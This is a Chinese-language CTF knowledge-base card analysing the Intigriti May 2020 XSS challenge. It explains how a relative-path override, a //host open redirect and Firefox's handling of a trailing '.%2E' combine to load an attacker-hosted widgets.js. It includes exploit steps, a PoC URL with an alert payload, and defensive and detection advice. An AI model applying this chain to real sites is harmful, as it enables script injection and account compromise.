---
id: ctf-web-relative-script-path-override-open-redirect-firefox-encoded-dot
title: Intigriti 2020-05 XSS 挑战：相对路径覆盖 + //host 开放重定向 + Firefox .%2E 尾点不被规范化，把相对 widgets.js 劫持到攻击者域执行同源 JS
type: scenario
domain: ctf
path: ctf/web
technique: relative-script-path-override-open-redirect-encoded-dot-firefox
tags:
- ctf
- xss
- firefox
- relative-path-override
- open-redirect
- path-traversal
- url-encoding
- script-src-hijack
- same-origin
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1010
  verified_at: '2026-12-09T21:49:11+08:00'
  notes: 已对照原文与图01-07核对：相对 script src=widgets.js、/a/ 目录导致相对路径覆盖、//host 开放重定向、Firefox 尾部 .%2E 含编码点不折叠而服务端折叠、%252f 双重编码需两次解码、最终 URL 从 physuru.github.io/intigriti_may_2020_solution/widgets.js 加载并弹 challenge.intigriti.io 均属实；图07 网络面板证实 Firefox/76.0 与 https://a/widgets.js 请求链；图01 证实仅 Firefox、alert(document.domain)。边界（https 目标、gist 不适用）已写入卡内；浏览器版本不作为产品区间，affected_versions 省略。
url: /docs/ctf/web/ctf-web-relative-script-path-override-open-redirect-firefox-encoded-dot/
draft: false
kb_aliases:
- Intigriti May 2020 XSS challenge
- 相对路径覆盖
- relative path override
- widgets.js 劫持
- //host 开放重定向
- Firefox %2E 路径规范化绕过
- '%252f 双重编码'
---

## 一句话结论

Intigriti 2020 年 5 月 XSS 挑战页面用相对路径 `<script async src="widgets.js">` 加载脚本；在 Firefox 中，把 URL 改成 `https://challenge.intigriti.io//<攻击者域>%252f<目录>/.%2E` 后三件事同时发生——`//host` 让服务器把路径当开放重定向跳到攻击者域、页面路径中的目录使浏览器以该目录为基准解析相对 `widgets.js`（相对路径覆盖）、末尾 `.%2E` 因含百分号编码的点而不被浏览器清理（但服务器把 `a/..` 规范化为 `/` 仍返回原页面）——最终浏览器从攻击者域加载 `widgets.js` 并在 challenge 域执行，满足 `alert(document.domain)`。

## 原理

- **相对路径覆盖（relative path override）**：页面在根路径 `/` 返回，HTML 里脚本用相对地址 `widgets.js`，正常解析到 `/widgets.js`。当访问 `https://challenge.intigriti.io/a/` 时，服务器仍返回同一页面，但浏览器把 URL 的目录部分视为 `/a/`，于是相对子资源被解析为 `/a/style.css`、`/a/widgets.js`——攻击者因此可以控制「相对路径的前缀」。
- **//host 开放重定向**：目标对 `https://challenge.intigriti.io//<location>` 返回 302 到 `https://<location>`（双斜杠被当作协议相对 URL 处理）。例如 `https://challenge.intigriti.io//physuru.github.io` 跳转到 `https://physuru.github.io`。`//` 后为空时不跳转，直接返回默认页。
- **Firefox 的编码点号差异**：浏览器与服务器对 `..` 段处理不同步。Firefox 在处理路径末尾的 `..` 时，如果点被百分号编码（至少一个），且 `..` 位于路径尽头，则不会把 `..` 与前一段路径折叠掉；而服务器端仍把 `.%2E` 解码/规范化为 `..`，将 `/<目录>/..` 视为 `/`，返回默认页面而非 404/重定向。
- **组合后的解析过程**：请求
  `https://challenge.intigriti.io//physuru.github.io%252fintigriti_may_2020_solution/.%2E`
  - 服务器端把末尾 `.%2E` 当作 `..` 做路径规范化（路径遍历只发生在服务端），该段被折叠后路径等价于 `//`，于是服务器返回默认页面（不跳转）——页面文档仍来自 `challenge.intigriti.io`。
  - 浏览器端不折叠末尾的编码点号，仍把 `//physuru.github.io%252fintigriti_may_2020_solution/` 视为当前目录来解析相对脚本 `widgets.js`，得到 `https://challenge.intigriti.io//physuru.github.io%252fintigriti_may_2020_solution/widgets.js`。
  - 该请求命中 `//host` 开放重定向，302 到攻击者域；`%252f` 第一次解码得 `%2f`，重定向后的服务端再解码一次成为 `/`，最终加载 `https://physuru.github.io/intigriti_may_2020_solution/widgets.js`。
  - 脚本以 `challenge.intigriti.io` 的文档上下文执行（同源），完成 XSS。
- **为什么需要 `%252f` 双重编码**：`//host` 重定向会对目标做一次 URL 解码，若只写 `%2f` 会在重定向时变成 `/` 或提前改变路径语义；写成 `%252f`，第一次解码得到 `%2f`，重定向后的服务端再解码一次才成为 `/`，从而让最终脚本 URL 的目录正确。
- **为什么只在 Firefox 成立**：该页面的相对资源解析依赖 Firefox 对「末尾编码点号」的不折叠行为；Chrome 等会先把 `.%2E` 规范化，使基础目录变为 `/`，相对脚本回到同源 `/widgets.js`，攻击者无法劫持。
- **危害（挑战语境）**：在目标域执行任意 JS（`alert(document.domain)` 即挑战要求），说明在真实站点上同样的「相对脚本路径 + 路径可控 + 开放重定向 + 浏览器规范化差异」组合可导致 XSS/脚本劫持（例如任意页面上的相对脚本被替换为攻击者脚本）。

## 触发条件

- 目标页面用相对路径加载脚本（`src="widgets.js"` 这类），且页面可由带目录的 URL（如 `/a/`）访问，服务器对未知路径回落到同一页面。
- 目标存在 `//<location>` 形式的开放重定向。
- 浏览器为 Firefox，且版本行为：路径末尾 `..` 中至少一个点被百分号编码时不被浏览器折叠（原文 Firefox 76 验证）。
- 攻击者可将同名脚本托管在重定向目标域的可控路径下（挑战中用 GitHub Pages 目录）。
- 重定向目标须为 HTTPS（原文注明 http 本地测试不成功），且 GitHub gist 不适用。

## 利用步骤

1. 确认页面 HTML 中的脚本为相对路径：`<script async src="widgets.js" charset="utf-8"></script>`。
2. 确认带目录访问（`/a/`）时服务器仍返回同一页面，且浏览器相对资源请求变为 `/<目录>/widgets.js`（相对路径覆盖）。
3. 确认 `https://target//<location>` 为开放重定向（如 `//physuru.github.io` → `https://physuru.github.io`）。
4. 在攻击者控制的 HTTPS 域目录下放置 `widgets.js`，内容为挑战要求/攻击 payload（如 `alert(document.domain)`）。
5. 构造最终 URL：
   `https://challenge.intigriti.io//physuru.github.io%252fintigriti_may_2020_solution/.%2E`
6. 在 Firefox 打开该 URL：页面文档来自 `challenge.intigriti.io`，浏览器把相对 `widgets.js` 解析到 `//physuru.github.io%252f.../widgets.js`，开放重定向 302 到攻击者域脚本并执行（原文弹窗显示 `challenge.intigriti.io`）。

## PoC

```text
https://challenge.intigriti.io//physuru.github.io%252fintigriti_may_2020_solution/.%2E
```

攻击者域脚本（目录 `intigriti_may_2020_solution/widgets.js`）：

```javascript
alert(document.domain);
```

关键构造说明：

```text
//                       -> 触发 //host 开放重定向
physuru.github.io%252f  -> 第一次解码得 %2f，重定向后再解码为 /（目录分隔）
intigriti_may_2020_solution/
.%2E                    -> Firefox 不折叠（末尾、含编码点），服务器将其视为 .. 后仍返回默认页
```

## 变体与关联

- 变体：目录名、攻击者域、托管目录可任意；`widgets.js` 可换成任意会在页面加载的脚本名；payload 可为 `alert(document.domain)` 或任意同源 JS。
- 变体：其它「相对路径 + 路径可控」场景可只利用相对路径覆盖（如 `/a/../` 前缀）配合任意开放重定向或同域可控目录；`%252f` 适用于需要经重定向再解码一次的场合。
- 关联：[[web-generic-open-redirect-url-parser-confusion-bypass]]（开放重定向的解析差异利用）；[[web-generic-xss-eval-location-pathname-nginx-percent2f-js-syntax]]（路径/编码差异影响 JS 执行）；本卡是「相对脚本路径覆盖 + 开放重定向 + Firefox 编码点」的 CTF 组合链。
- 边界：Chrome 等浏览器会规范化末尾 `.%2E`，链路失效；重定向为非 HTTPS、目标域不支持目录托管或脚本 MIME 类型不对时会失败。

## 检测与防御

- 防御：页面内脚本使用绝对路径或带完整性校验（SRI）；配置 CSP `script-src` 白名单，禁止从非预期域加载脚本。
- 防御：修复 `//host` 形式的开放重定向（对路径做严格解析，拒绝协议相对 URL、双斜杠与外部主机）；对未知路径返回 404 而不是回落到首页。
- 防御：不依赖浏览器对 `..`/编码点的规范化差异，服务器统一规范化并拒绝含编码点号的路径。
- 检测：访问日志中出现 `//外部域` 形式的路径、`%252f`/`%2e` 等双重编码痕迹；页面源中出现对外部脚本域的请求（尤其 Referer 为本站）。
